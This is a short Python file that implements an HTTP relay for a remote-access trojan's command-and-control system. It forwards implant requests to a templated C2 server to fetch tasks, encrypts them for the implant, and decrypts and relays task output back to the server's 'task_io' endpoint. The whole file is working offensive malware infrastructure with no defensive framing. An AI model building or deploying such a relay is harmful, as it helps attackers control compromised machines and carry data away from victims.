class RequestHandler(BaseHTTPRequestHandler):
	def do_GET(self):
		id = self.path
		id = id.replace('/?id=', '') #id is a base64 encoded string
		get_request = requests.get("{{C2_SERVER}}/api/rats/" + id + "/get_task")
		task = get_request.text #task is taskid:base64encodedtask
		task = Crypto.enc(task)
		self.send_response(200)
		self.send_header("Content-type", "text/plain")
		self.end_headers()
		self.wfile.write(task)

	def do_POST(self):
		content_length = int(self.headers['Content-Length'])
		post_data = self.rfile.read(content_length)
		post_data = Crypto.dec(post_data)
		task_id,task = post_data.decode().split(':')
		post_request = requests.post("{{C2_SERVER}}/api/tasks/" + task_id + "/task_io", data=task)
		self.send_response(200)
		self.end_headers()

httpd = HTTPServer(('', 8080), RequestHandler)
httpd.serve_forever()
